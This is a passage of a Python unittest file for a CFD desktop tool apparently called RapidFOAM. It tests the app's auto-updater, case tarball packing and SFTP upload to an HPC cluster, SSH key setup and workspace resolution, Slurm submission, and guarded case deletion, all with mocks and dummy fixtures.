        from rapidfoam.web.services import updater

        updater.clear_update_cache()
        self.addCleanup(updater.clear_update_cache)

        dl_gate = threading.Event()
        applied = threading.Event()
        calls: dict[str, int] = {"download": 0, "wait_exit": 0, "apply_restart": 0}

        fake_asset = SimpleNamespace(Version="99.1.0", NotesMarkdown="Delta update")
        fake_info = SimpleNamespace(TargetFullRelease=fake_asset)

        seen_sources: list[object] = []

        class _FakeHttpSource:
            def __init__(self, url: str):
                self.url = url

        class _FakeManager:
            def __init__(self, source):
                seen_sources.append(source)

            def get_app_id(self) -> str:
                return "RapidFOAMStudio"

            def get_update_pending_restart(self):
                return None

            def check_for_updates(self):
                return fake_info

            def download_updates(self, info, progress_cb=None):
                calls["download"] += 1
                if progress_cb:
                    progress_cb(45)
                dl_gate.wait(timeout=2.0)
                if progress_cb:
                    progress_cb(100)

            def wait_exit_then_apply_updates(self, target, silent=False, restart=True):
                calls["wait_exit"] += 1

            def apply_updates_and_restart(self, target):
                calls["apply_restart"] += 1
                applied.set()

        fake_vp = SimpleNamespace(UpdateManager=_FakeManager, HttpSource=_FakeHttpSource)
        with patch("rapidfoam.web.state.is_frozen", return_value=True), \
                patch.object(updater, "_velopack_module", return_value=fake_vp):
            self.assertTrue(updater.can_auto_update())
            self.assertIsInstance(seen_sources[-1], _FakeHttpSource)
            self.assertEqual(seen_sources[-1].url, updater.VELOPACK_FEED_URL)
            res = asyncio.run(api_app_update_check(force=True))
            self.assertTrue(res["available"])
            self.assertTrue(res["can_auto_install"])
            self.assertEqual(res["latest_version"], "99.1.0")
            self.assertIn(res["state"], ("downloading", "ready"))

            # Wait briefly for progress callback to report 45%, then release download gate.
            deadline = _time.monotonic() + 2.0
            while _time.monotonic() < deadline:
                st = asyncio.run(api_app_update_status())
                if st["progress"] >= 45:
                    break
                _time.sleep(0.01)
            dl_gate.set()

            deadline = _time.monotonic() + 2.0
            st = {}
            while _time.monotonic() < deadline:
                st = asyncio.run(api_app_update_status())
                if st["ready_to_restart"]:
                    break
                _time.sleep(0.01)
            self.assertEqual(st["state"], "ready")
            self.assertEqual(st["progress"], 100)
            self.assertTrue(st["ready_to_restart"])
            self.assertEqual(calls["download"], 1)
            # Must NOT spawn a premature Update.exe --norestart during background download
            # (it would race with apply_updates_and_restart and prevent the app from relaunching).
            self.assertEqual(calls["wait_exit"], 0)

            # Clicking "Restart to update" applies immediately without re-downloading.
            inst = asyncio.run(api_app_update_install())
            self.assertTrue(inst["started"])
            self.assertTrue(inst["restarting"])
            self.assertTrue(applied.wait(timeout=2.0))
            self.assertEqual(calls["download"], 1)
            self.assertEqual(calls["apply_restart"], 1)
            # Shutdown hook is a no-op once an explicit restart is underway.
            self.assertFalse(updater.apply_staged_update_on_exit())
            self.assertEqual(calls["wait_exit"], 0)

        # Separate scenario: closing the app normally (X) with a staged update applies silently on exit.
        updater.clear_update_cache()
        dl_gate.set()
        with patch("rapidfoam.web.state.is_frozen", return_value=True), \
                patch.object(updater, "_velopack_module", return_value=fake_vp):
            asyncio.run(api_app_update_check(force=True))
            deadline = _time.monotonic() + 2.0
            while _time.monotonic() < deadline:
                if asyncio.run(api_app_update_status())["ready_to_restart"]:
                    break
                _time.sleep(0.01)
            self.assertTrue(updater.apply_staged_update_on_exit())
            self.assertEqual(calls["wait_exit"], 1)
            self.assertFalse(updater.apply_staged_update_on_exit())
            self.assertEqual(calls["wait_exit"], 1)

    def test_desktop_pick_port_returns_bindable_port(self):
        from rapidfoam.web.desktop import pick_port

        port = pick_port(preferred=0)
        self.assertGreater(port, 0)

    def test_pack_case_tarball_and_direct_cluster_upload(self):
        import io
        import tarfile
        import tempfile

        from rapidfoam.web.ssh_client import ClusterSSHClient, pack_case_tarball

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "wing_case"
            (root / "0").mkdir(parents=True)
            (root / "0" / "U").write_text("U field\n", encoding="utf-8")
            (root / "system").mkdir()
            (root / "system" / "controlDict").write_text("endTime 500;\n", encoding="utf-8")
            (root / "run.sh").write_text("#!/bin/bash\necho hi\n", encoding="utf-8")
            (root / "convergence_monitor.py").write_text("print('ok')\n", encoding="utf-8")
            # Heavy post-solve artifacts that must NOT be packed for upload.
            (root / "processor0").mkdir()
            (root / "processor0" / "junk").write_text("x", encoding="utf-8")
            (root / "postProcessing").mkdir()
            (root / "postProcessing" / "f.dat").write_text("x", encoding="utf-8")
            (root / "500").mkdir()
            (root / "500" / "p").write_text("x", encoding="utf-8")
            (root / "log.simpleFoam").write_text("log", encoding="utf-8")

            # Generated plinth STL stays in tarball while cached body STL is excluded & hardlinked.
            tri_dir = root / "constant" / "triSurface"
            tri_dir.mkdir(parents=True)
            (tri_dir / "body.stl").write_text("big body\n", encoding="utf-8")
            (tri_dir / "plinth.stl").write_text("generated plinth\n", encoding="utf-8")

            raw = pack_case_tarball(root, exclude_tri_stls={"body.stl"})
            with tarfile.open(fileobj=io.BytesIO(raw), mode="r:gz") as tar:
                members = {m.name: m for m in tar.getmembers()}
            self.assertIn("0/U", members)
            self.assertIn("system/controlDict", members)
            self.assertIn("run.sh", members)
            self.assertIn("constant/triSurface/plinth.stl", members)
            self.assertNotIn("constant/triSurface/body.stl", members)
            self.assertEqual(members["run.sh"].mode, 0o755)
            self.assertEqual(members["convergence_monitor.py"].mode, 0o755)
            self.assertEqual(members["system/controlDict"].mode, 0o644)
            self.assertNotIn("processor0/junk", members)
            self.assertNotIn("postProcessing/f.dat", members)
            self.assertNotIn("500/p", members)
            self.assertNotIn("log.simpleFoam", members)

            # Verify upload_case_directory streams tarball, extracts, and hardlinks cached STL.
            cli = ClusterSSHClient()
            put_calls: list[tuple[int, str]] = []
            cmds: list[str] = []

            class _FakeSFTP:
                def putfo(self, bio, path):
                    put_calls.append((len(bio.read()), path))

            def _fake_cmd(cmd, timeout=120):
                cmds.append(cmd)
                return (0, "", "")

            with patch.object(cli, "ensure_remote_dir"), \
                    patch.object(cli, "get_sftp", return_value=_FakeSFTP()), \
                    patch.object(cli, "run_command", side_effect=_fake_cmd):
                size = cli.upload_case_directory(
                    root,
                    "/work/club/somchai/cases/wing_case",
                    linked_stls={"body.stl": "/work/club/somchai/stl/body.stl"},
                )
            self.assertEqual(size, len(raw))
            self.assertEqual(len(put_calls), 1)
            self.assertTrue(put_calls[0][1].startswith("/work/club/somchai/cases/wing_case/.rapidfoam_upload_"))
            self.assertTrue(any("tar -xzf" in c and "ln -f" in c for c in cmds))
            # A layering dictionary or STL the regenerated case no longer has must go first.
            extract = next(c for c in cmds if "tar -xzf" in c)
            stale = extract[:extract.index("tar -xzf")]
            self.assertIn("rm -f /work/club/somchai/cases/wing_case/system/snappyHexMeshDict_layering", stale)
            self.assertIn("/work/club/somchai/cases/wing_case/constant/triSurface/*.stl", stale)

    def test_ssh_workspace_resolution_key_validation_and_friendly_errors(self):
        import socket

        from rapidfoam.web.ssh_client import (
            friendly_ssh_error,
            normalize_member_name,
            resolve_remote_workspace,
            validate_key_content,
        )

        self.assertEqual(normalize_member_name(" Somchai K.! "), "somchai_k")
        self.assertEqual(
            resolve_remote_workspace("club", remote_base_path="/work/project/escience/cudr", member_name="Somchai"),
            "/work/project/escience/cudr/somchai",
        )
        self.assertEqual(
            resolve_remote_workspace("jdoe", remote_repo_path="/work/{username}/RapidFOAM"),
            "/work/jdoe/RapidFOAM",
        )
        self.assertEqual(resolve_remote_workspace("jdoe"), "~/RapidFOAM")

        with self.assertRaises(ValueError) as pub_ctx:
            validate_key_content("ssh-ed25519 AAAAC3Nza... user@host", "id_ed25519.pub")
        self.assertIn("public key", str(pub_ctx.exception))

        with self.assertRaises(ValueError) as ppk_ctx:
            validate_key_content("PuTTY-User-Key-File-3: ssh-ed25519", "key.ppk")
        self.assertIn("PuTTY", str(ppk_ctx.exception))

        self.assertIn("VPN", friendly_ssh_error(socket.gaierror("getaddrinfo failed"), host="hpc.uni.edu"))
        self.assertIn("Timed out", friendly_ssh_error(TimeoutError("timed out"), host="hpc.uni.edu"))
        self.assertIn("passphrase", friendly_ssh_error(RuntimeError("encrypted key requires passphrase")))

    def test_discover_local_ssh_and_setup_passwordless_key(self):
        import tempfile

        from rapidfoam.web.ssh_client import ClusterSSHClient, discover_local_ssh

        with tempfile.TemporaryDirectory() as tmp:
            ssh_dir = Path(tmp) / ".ssh"
            ssh_dir.mkdir()
            (ssh_dir / "id_ed25519").write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n", encoding="utf-8")
            (ssh_dir / "id_ed25519.pub").write_text("ssh-ed25519 AAAA user@host\n", encoding="utf-8")
            (ssh_dir / "known_hosts").write_text("hpc ssh-ed25519 AAAA\n", encoding="utf-8")
            (ssh_dir / "config").write_text(
                "Host myhpc\n  HostName hpc.example.edu\n  User clubuser\n"
                "  Port 2222\n  IdentityFile ~/.ssh/id_ed25519\n"
                "Host *\n  ServerAliveInterval 60\n",
                encoding="utf-8",
            )

            found = discover_local_ssh(ssh_dir)
            self.assertEqual([k["name"] for k in found["keys"]], ["id_ed25519"])
            self.assertEqual(len(found["aliases"]), 1)
            self.assertEqual(found["aliases"][0]["alias"], "myhpc")
            self.assertEqual(found["aliases"][0]["host"], "hpc.example.edu")
            self.assertEqual(found["aliases"][0]["port"], 2222)

            # Test setup_passwordless_key writes a valid Ed25519 keypair and installs to authorized_keys.
            cli = ClusterSSHClient()
            cli.host = "hpc.example.edu"
            cli.port = 22
            cli.username = "clubuser"
            cli.remote_base_path = "/work/project/escience/club"
            cli.remote_repo_path = "/work/project/escience/club/somchai"
            cli.member_name = "somchai"

            ran_cmds: list[str] = []
            reconnect_calls: list[dict] = []

            def _fake_run(cmd, timeout=20):
                ran_cmds.append(cmd)
                return (0, "", "")

            def _fake_connect(**kw):
                reconnect_calls.append(kw)
                return {"connected": True}

            with patch.object(cli, "ensure_connected", return_value=True), \
                    patch.object(cli, "run_command", side_effect=_fake_run), \
                    patch.object(cli, "connect", side_effect=_fake_connect):
                res = cli.setup_passwordless_key(member_name="Somchai", key_dir=ssh_dir)

            self.assertTrue(res["success"])
            self.assertTrue(Path(res["key_path"]).is_file())
            self.assertIn("BEGIN OPENSSH PRIVATE KEY", Path(res["key_path"]).read_text(encoding="utf-8"))
            self.assertTrue(res["comment"].startswith("rapidfoam:somchai@"))
            self.assertTrue(any("authorized_keys" in c for c in ran_cmds))
            self.assertEqual(len(reconnect_calls), 1)
            self.assertEqual(reconnect_calls[0]["key_path"], res["key_path"])

    def test_generate_and_submit_uploads_case_directly_when_cluster_has_no_repo(self):
        case_name = "test_zero_code_upload"
        case_dir = Path("cases") / case_name
        cfg_path = Path("configs") / f"{case_name}.json"
        stl_dir = Path("stl")
        stl_dir.mkdir(exist_ok=True)
        stl_file = stl_dir / "test_zero_code_wing.stl"
        stl_file.write_text(
            "solid w\nfacet normal 0 0 1\nouter loop\n"
            "vertex 0 0 0\nvertex 1 0 0\nvertex 0 1 0\n"
            "endloop\nendfacet\nendsolid w\n",
            encoding="utf-8",
        )
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        self.addCleanup(lambda: cfg_path.unlink() if cfg_path.exists() else None)
        self.addCleanup(lambda: stl_file.unlink() if stl_file.exists() else None)

        uploaded: list[tuple[Path, str, dict]] = []

        def _fake_upload_dir(local_d, remote_d, linked_stls=None):
            uploaded.append((Path(local_d), remote_d, dict(linked_stls or {})))
            return 12345

        req = GenerateCaseRequest(
            config={
                "case_name": case_name,
                "stl_files": ["test_zero_code_wing.stl"],
                "flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
                "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
            },
            upload_to_cluster=True,
            generate_remotely=True,
            generate_locally=False,
            submit_slurm=True,
        )
        with patch.object(ssh_client, "ensure_connected", return_value=True), \
                patch.object(ssh_client, "remote_repo_path", "/work/project/escience/club/somchai"), \
                patch.object(ssh_client, "upload_file_if_changed", return_value=False), \
                patch.object(ssh_client, "upload_text"), \
                patch.object(ssh_client, "remote_file_exists", return_value=False), \
                patch.object(ssh_client, "upload_case_directory", side_effect=_fake_upload_dir), \
                patch.object(ssh_client, "submit_job", return_value={"success": True, "job_id": "424242"}):
            res = asyncio.run(api_case_generate_and_submit(req))

        self.assertTrue(res["success"])
        self.assertTrue(res["local_actions"]["generated_locally"])
        self.assertEqual(res["cluster_actions"]["cached_stls"], ["test_zero_code_wing.stl"])
        self.assertEqual(res["cluster_actions"]["uploaded_stls"], [])
        self.assertEqual(len(uploaded), 1)
        self.assertEqual(uploaded[0][1], f"/work/project/escience/club/somchai/cases/{case_name}")
        self.assertEqual(
            uploaded[0][2],
            {"test_zero_code_wing.stl": "/work/project/escience/club/somchai/stl/test_zero_code_wing.stl"},
        )
        self.assertEqual(res["cluster_actions"]["uploaded_case_bytes"], 12345)
        self.assertEqual(res["cluster_actions"]["slurm_submit"]["job_id"], "424242")

    def test_auto_connect_endpoint_respects_flag_and_handles_offline(self):
        from rapidfoam.web.routers.cluster import api_cluster_auto_connect

        # Disabled auto_connect skips quietly without calling ssh_client.connect.
        with patch.object(ssh_client, "ensure_connected", return_value=False), \
                patch("rapidfoam.web.routers.cluster.get_saved_cluster_config", return_value={
                    "host": "hpc", "username": "u", "key_path": "/k", "auto_connect": False,
                }), \
                patch.object(ssh_client, "connect") as mock_conn:
            res = asyncio.run(api_cluster_auto_connect())
        self.assertFalse(res["connected"])
        self.assertFalse(res["attempted"])
        mock_conn.assert_not_called()

        # Enabled with saved key connects cleanly.
        with patch.object(ssh_client, "ensure_connected", return_value=False), \
                patch("rapidfoam.web.routers.cluster.get_saved_cluster_config", return_value={
                    "host": "hpc", "username": "u", "key_path": "/k", "auto_connect": True,
                    "remote_base_path": "/work/project/escience/Rapidamente", "member_name": "somchai",
                }), \
                patch.object(ssh_client, "connect", return_value={
                    "connected": True, "host": "hpc", "username": "u", "member_name": "somchai",
                }) as mock_conn:
            res_ok = asyncio.run(api_cluster_auto_connect())
        self.assertTrue(res_ok["connected"])
        self.assertTrue(res_ok["attempted"])
        mock_conn.assert_called_once()

        # Offline failure returns HTTP 200 with connected=False instead of raising.
        with patch.object(ssh_client, "ensure_connected", return_value=False), \
                patch("rapidfoam.web.routers.cluster.get_saved_cluster_config", return_value={
                    "host": "hpc", "username": "u", "password": "pw", "auto_connect": True,
                }), \
                patch.object(ssh_client, "connect", side_effect=ConnectionError("VPN required")):
            res_off = asyncio.run(api_cluster_auto_connect())
        self.assertFalse(res_off["connected"])
        self.assertTrue(res_off["attempted"])
        self.assertIn("VPN", res_off["reason"])

    def test_case_delete_enforces_own_member_workspace_and_blocks_running(self):
        # 1. Shared club base without chosen member nickname -> 400.
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "remote_base_path", "/work/project/escience/Rapidamente"), \
                patch.object(ssh_client, "member_name", ""), \
                patch.object(ssh_client, "remote_repo_path", "/work/project/escience/Rapidamente"):
            with self.assertRaises(HTTPException) as ctx:
                asyncio.run(api_case_delete("some_case"))
            self.assertEqual(ctx.exception.status_code, 400)

        # 2. Currently running SLURM job -> 409.
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "remote_base_path", "/work/project/escience/Rapidamente"), \
                patch.object(ssh_client, "member_name", "somchai"), \
                patch.object(ssh_client, "remote_repo_path", "/work/project/escience/Rapidamente/somchai"), \
                patch.object(ssh_client, "is_case_running", return_value=True):
            with self.assertRaises(HTTPException) as ctx2:
                asyncio.run(api_case_delete("somchai_running"))
            self.assertEqual(ctx2.exception.status_code, 409)

        # 3. Own member workspace & not running -> deletes cleanly inside somchai/cases/.
        cmds: list[str] = []

        def _fake_rm(cmd):
            cmds.append(cmd)
            return (0, "__DELETED__\n", "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "remote_base_path", "/work/project/escience/Rapidamente"), \
                patch.object(ssh_client, "member_name", "somchai"), \
                patch.object(ssh_client, "remote_repo_path", "/work/project/escience/Rapidamente/somchai"), \
                patch.object(ssh_client, "is_case_running", return_value=False), \
                patch.object(ssh_client, "run_command", side_effect=_fake_rm):
            res = asyncio.run(api_case_delete("somchai_old_run"))
        self.assertTrue(res["success"])
        self.assertTrue(res["deleted_remote"])
        self.assertIn("/work/project/escience/Rapidamente/somchai/cases/somchai_old_run", cmds[0])


if __name__ == "__main__":
    unittest.main()



